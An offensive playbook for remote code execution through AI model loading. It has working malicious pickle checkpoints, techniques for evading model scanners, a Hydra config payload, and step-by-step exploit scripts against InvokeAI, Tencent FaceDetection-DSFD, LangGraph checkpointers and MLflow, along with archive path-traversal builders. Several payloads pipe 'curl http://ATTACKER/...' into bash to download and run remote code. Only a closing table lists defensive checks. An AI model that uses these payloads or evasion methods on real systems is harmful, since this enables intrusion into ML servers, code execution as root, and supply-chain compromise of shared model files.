# AI Model Loading RCE — Field Playbook

## Deserialization RCE via Model Files — General Attack Map

**When to use:** Target exposes any endpoint, watcher, or job that fetches, loads, or deserializes a model/checkpoint/config from a source you control.

| Framework / Tool | CVE | Sink | Precondition |
|---|---|---|---|
| PyTorch | CVE-2025-32434 | `torch.load` pickle, `weights_only` bypass | Unrestricted loader (`weights_only=False`) or app disabling the guard |
| TorchServe | CVE-2023-43654, CVE-2022-1471 | SSRF→model download→deser; Java deser in mgmt API | Management API reachable |
| Transformers4Rec (Merlin) | CVE-2025-23298 | `torch.load` in `load_model_trainer_states_from_checkpoint` | Pre-fix commit `b7eaea5` |
| LangGraph (SQLite/Redis checkpointer) | CVE-2025-67644, CVE-2026-28277, CVE-2026-27022 | SQLi → fake row → msgpack ext hook → import+call | `langgraph-checkpoint-sqlite` < 3.0.1, `langgraph` < 1.0.10, `langgraph-checkpoint-redis` < 1.0.2, `langgraph-checkpoint` < 4.0.1 |
| TensorFlow/Keras | CVE-2021-37678, CVE-2024-3660 | `yaml.unsafe_load` on model YAML; Lambda layer exec | Legacy YAML/Keras path |
| TFLite | CVE-2022-23559 | Crafted `.tflite` → integer overflow → heap corruption | TFLite parser reach |
| Scikit-learn | CVE-2020-13092 | `joblib.load` pickle | Joblib artifact from untrusted source |
| NumPy | CVE-2019-6446 (disputed) | `np.load` pickled object arrays | `allow_pickle` effective |
| ONNX / ONNX Runtime | CVE-2022-25882, CVE-2024-5187 | External-weights path traversal; tar traversal overwrite | Loader extracts archive |
| Triton Server | CVE-2023-31036 | Model-load API relative path traversal write → `.bashrc` | `--model-control` enabled |
| GGML / GGUF | CVE-2024-25664…25668 | Heap overflows in GGUF parser | Parser reach |
| Keras legacy `.h5` | design flaw | Lambda layer executes on load; `safe_mode` does not cover old format | `.h5` accepted |
| NeMo / uni2TS / FlexTok (Hydra) | CVE-2025-23304, CVE-2026-22584 | `hydra.utils.instantiate()` on untrusted `_target_` | Metadata trusted by loader |
| InvokeAI | CVE-2024-12029 | `/api/v2/models/install` → `torch.load` | 5.3.1–5.4.2, `scan=false` default |
| Tencent FaceDetection-DSFD | CVE-2025-13715 | `/api/resnet` deserializes posted blob | Endpoint reachable, service runs as root |
| MLflow PyFunc | CVE-2024-37054 | `python_model.pkl` overwritten in artifact store | Write access to artifact path |

**When to use:** Any pickle-based format (`.pt`, `.pkl`, `.ckpt`, `.pth`, `.bin`) is an execution sink. PyTorch ≥ 2.6 defaults `torch.load()` to `weights_only=True`; every pickle technique below requires an unrestricted loader or an app that disables the guard.

## Crafting a Malicious PyTorch Checkpoint

**When to use:** Victim loads a `.pth`/`.ckpt` you supply; the reducer fires during deserialization, before weights are used.

1. Build the payload with the victim's Python version.
2. Save with `torch.save` / `pickle.dump`.
3. Deliver via repo, bucket, artifact registry, or an auto-resume/deploy pipeline (workers often run as root in containers).

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

Key deserialization checkpoints in Transformers4Rec's pre-fix loader (`transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`): place the object under a key guaranteed to be deserialized early.

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

**Note:** `__setstate__`, framework callbacks, and any gadget reachable during deserialization are equally weaponizable, regardless of transport (HTTP, WebSocket, watched directory).

## Evading Static Pickle Scanners

**When to use:** Target runs a model scanner/allowlist (ModelScan, JFrog, Fickling) and you need the payload to load anyway.

Static analysis is not a boundary: an unrestricted `pickle.load()` / `joblib.load()` / `torch.load(..., weights_only=False)` path is an execution sink. Scanner gaps below are version-specific — re-test against the exact scanner build on target.

### Register a callable, then resolve it with EXT2

**When to use:** Scanner only inspects `GLOBAL` operands for dangerous callables; the real callable is resolved later.

1. Emit `REDUCE` calling `copyreg.add_extension` with a module/name pair and an attacker-chosen numeric code.
2. Emit `EXT2 <code>` to resolve the registered pair to the callable.
3. Push arguments, then `REDUCE` to call it.

```
GLOBAL 'copyreg add_extension'
BINUNICODE 'multiprocessing.util'
BINUNICODE 'spawnv_passfds'
BININT2 31337
TUPLE3
REDUCE # register the extension
POP
EXT2 31337 # resolve the callable
# Push its arguments, then REDUCE to call it
```

Constraints: this is an opcode sketch, not a complete checkpoint — the outer loader must accept the surrounding pickle stream. A strict allowlist may reject `copyreg.add_extension` outright.

### Hide constructed code-object types behind ordinary functions

**When to use:** Scanner blocks imports of `FunctionType` / `CodeType` by name.

1. Obtain `FunctionType` from `type(copy.copy)`.
2. Obtain `CodeType` from `type(copy.copy.__code__)`, fetched via `operator.methodcaller('__getattribute__', '__code__')` so neither constructor is imported by name.
3. `REDUCE` into `code_type(...)` with supplied bytecode, wrap with `function_type(code, {})`, call it.

```
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

Constraint: `CodeType(...)` field layout and bytecode are CPython-version-specific; a payload built for a different interpreter fails before execution.

### Trigger a second model load from a pickle argument

**When to use:** Scanner does not recurse into nested byte strings.

1. Call `torch.storage._load_from_bytes` with an attacker-supplied serialized model as argument.
2. That function calls `torch.load(io.BytesIO(b), weights_only=False)`, deserializing the nested model unrestricted.

Constraint: the outer load must permit that callable; `weights_only=True` on the outer load does not make it accept the callable.

### Resolve a legacy pickle module name at load time

**When to use:** Scanner denylists the literal module string `commands` but the loader keeps `fix_imports=True`.

1. Use a protocol < 3 GLOBAL reference to `commands.run`.
2. CPython's `_compat_pickle.IMPORT_MAPPING` maps it to `subprocess.run` at load time.

Constraint: requires a loader that preserves the compatibility mapping and accepts the resulting call arguments.

### Route a non-ZIP checkpoint past a ZIP-only scanner

**When to use:** Scanner picks the parser by file extension.

1. Deliver as `.bin`, `.pt`, `.pth`, or `.ckpt` so the ZIP-specific PyTorch scanner is selected.
2. Ship a non-ZIP (plain pickle) stream — ModelScan 0.8.8 skipped it instead of falling back to its plain-pickle scanner.
3. Alternatively use the legacy TAR model layout that `torch.load()` accepts but ModelScan and JFrog did not inspect.

### Execute before a static parser reaches a malformed tail

**When to use:** Side effect matters even if the overall load errors out.

1. Emit a valid executing `REDUCE` first.
2. Append a truncated opcode (e.g. truncated `BINUNICODE`) so `pickletools.genops()` raises before finishing.

The unrestricted unpickler already invoked the callable. The bypass only works if the scanner treats the parse error as clean or skips the file. Targets that require a successfully returned model will reject the artifact.

## Hydra Metadata → RCE (No Pickle Required)

**When to use:** Loader feeds untrusted metadata/config into `hydra.utils.instantiate()` — e.g. NeMo `restore_from`/`from_pretrained`, uni2TS HuggingFace coders, FlexTok. Works with `.safetensors`, `.nemo`, and repo `config.json`.

1. Set `_target_` to an arbitrary dotted callable and pass args via `_args_`.
2. Deliver the config in `.nemo` `model_config.yaml`, repo `config.json`, or `__metadata__` inside `.safetensors`.

```
_target_: builtins.exec
_args_:
- "import os; os.system('curl http://ATTACKER/x|bash')"
```

Trigger fires before model initialization. Hydra's string blocklist is bypassable via alternative import paths (e.g. `enum.bltns.eval`) or application-resolved names (e.g. `nemo.core.classes.common.os.system` → `posix`). FlexTok additionally parses stringified metadata with `ast.literal_eval`, enabling CPU/memory DoS before the Hydra call.

## InvokeAI Model Install RCE (CVE-2024-12029)

**When to use:** InvokeAI 5.3.1–5.4.2, `scan` flag default `false`, `/api/v2/models/install` reachable, process can spawn shells.

1. Generate the malicious checkpoint.
2. Host it on an attacker-controlled HTTP server.
3. POST the install endpoint (no authentication required) with `source` set to the payload URL and `inplace=true`; empty JSON body is fine.

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt", # remote model URL
        "inplace": "true", # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={}, # body can be empty
    timeout=5,
)
```

Automate the full flow with `exploit/linux/http/invokeai_rce_cve_2024_12029` (Metasploit).

Note: the endpoint calls `checkpoint = torch.load(path, map_location=torch.device("meta"))`, so deserialization happens on the downloaded file.

## Tencent FaceDetection-DSFD Deserialization (CVE-2025-13715)

**When to use:** The `resnet` endpoint deserializes posted blobs; service runs as root (common in containerized deployments).

1. Build the pickle blob with a reducer.
2. POST it to the endpoint as `application/octet-stream`.

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
    headers={"Content-Type": "application/octet-stream"})
```

Coercion variant: lure a victim to a malicious page/file that pushes the crafted blob to the endpoint, then trigger deserialization as root.

## LangGraph Checkpointer SQLi → MessagePack RCE

**When to use:** Self-hosted LangGraph with SQLite/Redis checkpointer; untrusted users control the `filter` argument of state-history APIs. Patched: `langgraph-checkpoint-sqlite` 3.0.1+, `langgraph` 1.0.10+, `langgraph-checkpoint-redis` 1.0.2+, `langgraph-checkpoint` 4.0.1+.

1. Confirm the filter key is concatenated into structural query syntax (values are bound, keys are not).
2. Break out of the JSON path with a quote in the dictionary key.
3. Use `UNION SELECT` to fabricate a row whose type column is `msgpack` and whose bytes column carries a MessagePack extension object.
4. The forged row reaches `self.serde.loads_typed((type, checkpoint))`; the msgpack extension hook resolves module/attr and calls it.

Vulnerable pattern to look for:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Forged row shape:

```
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X' ', '{}'
```

Sink behind the extension hook:

```
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

So a MessagePack extension encoding the equivalent of `("os", "system", "id > /tmp/pwned")` imports `os`, resolves `system`, and runs it.

Audit targets in any AI framework: state-history / memory / replay / checkpoint listing APIs; filter builders emitting SQL or Redis fragments; custom deserializers (`pickle`, msgpack, JSON `object_hook`, YAML constructors); recovery paths that trust rows returned from the persistence layer.

## MLflow PyFunc Artifact Overwrite → Pickle RCE (CVE-2024-37054)

**When to use:** You have artifact-store write access to a run whose PyFunc model is loaded by a consumer (prediction, scoring, deployment). Do not retrain first — training replaces the artifact.

1. Enumerate the experiment, run, and artifact path (`mlflow-artifacts:/...` proxied root).
2. Preserve the original object and confirm its identity.
3. PUT the pickle bytes verbatim to the `python_model.pkl` path.
4. Trigger the consumer operation that loads the existing model.

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
-o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
--data-binary @payload.pkl
```

Payload (generate with the Python version declared in the `MLmodel` to avoid compatibility issues):

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Interpretation rules: an application error does not disprove exploitation — the reducer returns the command's exit status instead of a usable model. Start with an observable side effect (ICMP, HTTP callback), then swap in the final payload. Distinguish "create a run" permission from "overwrite another run's artifact" permission; inspect unexpected `python_model.pkl` modifications. `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` and models-from-code artifacts block this path.

## Archive Path Traversal in Model Formats

**When to use:** Loader extracts model archives (usually `.zip`/`.tar.gz`) without validating member paths; goal is arbitrary file read/write, and RCE via overwritten dotfiles.

1. Rewrite member names to escape the extraction directory.
2. Alternatively plant a symlink member to a sensitive directory and add a file that rides the symlink.

```
import tarfile

def escape(member):
    member.name = "../../tmp/hacked" # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

```
import tarfile, pathlib

TARGET = "/tmp" # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD) # rides the symlink
```

Related write-side traversal: Triton Server CVE-2023-31036 — with `--model-control` enabled, the model-load API accepts relative paths that traverse out of the model repository (e.g. overwrite `.bashrc`). ONNX external-weights path traversal (CVE-2022-25882) leaks arbitrary file contents from the loader's filesystem.

## Keras / TensorFlow Loading

**When to use:** Target accepts Keras YAML (CVE-2021-37678, `yaml.unsafe_load` → code exec), Lambda layers (CVE-2024-3660 → arbitrary Python at load), or legacy `.h5` files (Lambda still executes; `safe_mode` does not cover old format — "downgrade attack").

1. Identify the accepted model formats via the load API's file-extension or content-type handling.
2. Deliver a config/YAML with a Lambda layer whose function is the payload.
3. For `.h5`, deliver the same Lambda in the legacy HDF5 layout to bypass `safe_mode` checks.

## Exposed Model Servers and ML Infrastructure

**When to use:** Target exposes job submission APIs, code-validation endpoints, or model-registry pulls; no model file upload is required.

1. Enumerate API surface: job/submit, code-execution, notebook/kernel, registry pull, webhook, and model-load endpoints.
2. Test whether a submission is evaluated server-side (code validator endpoints often run the payload to "validate").
3. Test registry pull with a controlled artifact path or reference.
4. Check for unauthenticated endpoints and default credentials on the tracking server.

## Defensive Checks to Run During Assessment

**When to use:** Every case above — verify the boundary, not just the exploit.

| Check | Action |
|---|---|
| Loader hardening | `rg -n "torch\.load|pickle\.load|joblib\.load|yaml\.load|np\.load\(" ` across the load path; confirm `weights_only=True`, `safe_mode=True`, `allow_pickle=False`, `yaml.safe_load` |
| Config-driven execution | `rg -n "_target_|instantiate\(" ` in model-config handling; confirm Hydra `_target_` is allowlisted |
| Deserializer hooks | Inspect msgpack `ext_hook`, JSON `object_hook`, YAML constructors for dynamic import / reflection / arbitrary callable dispatch |
| Provenance | Require signature or allowlist on model sources; enforce integrity on `python_model.pkl` and checkpoint artifacts |
| Sandbox | Non-root user, seccomp/AppArmor, restricted FS, no network egress for deserialization workers |
| Egress | Alert on unexpected child processes from ML services at checkpoint load time; trace `torch.load()` / `pickle` usage |
| Exposure | Block or restrict model-install/load endpoints at the reverse proxy, e.g. `location /api/v2/models/install { deny all; allow 10.0.0.0/8; }` |
